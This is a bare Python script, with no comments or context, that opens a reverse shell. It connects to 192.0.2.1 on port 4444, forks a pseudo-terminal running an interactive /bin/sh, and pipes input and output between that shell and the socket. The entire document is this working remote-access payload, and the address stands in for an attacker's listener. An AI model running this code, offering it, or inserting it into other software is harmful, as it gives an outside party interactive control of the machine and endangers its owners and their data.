import os, pty, socket, select
s = socket.create_connection(('192.0.2.1', 4444))
pid, master = pty.fork()
if pid == 0:
    os.execl('/bin/sh', 'sh', '-i')
while True:
    ready, _, _ = select.select([s, master], [], [])
    if s in ready:
        os.write(master, s.recv(4096))
    if master in ready:
        s.sendall(os.read(master, 4096))
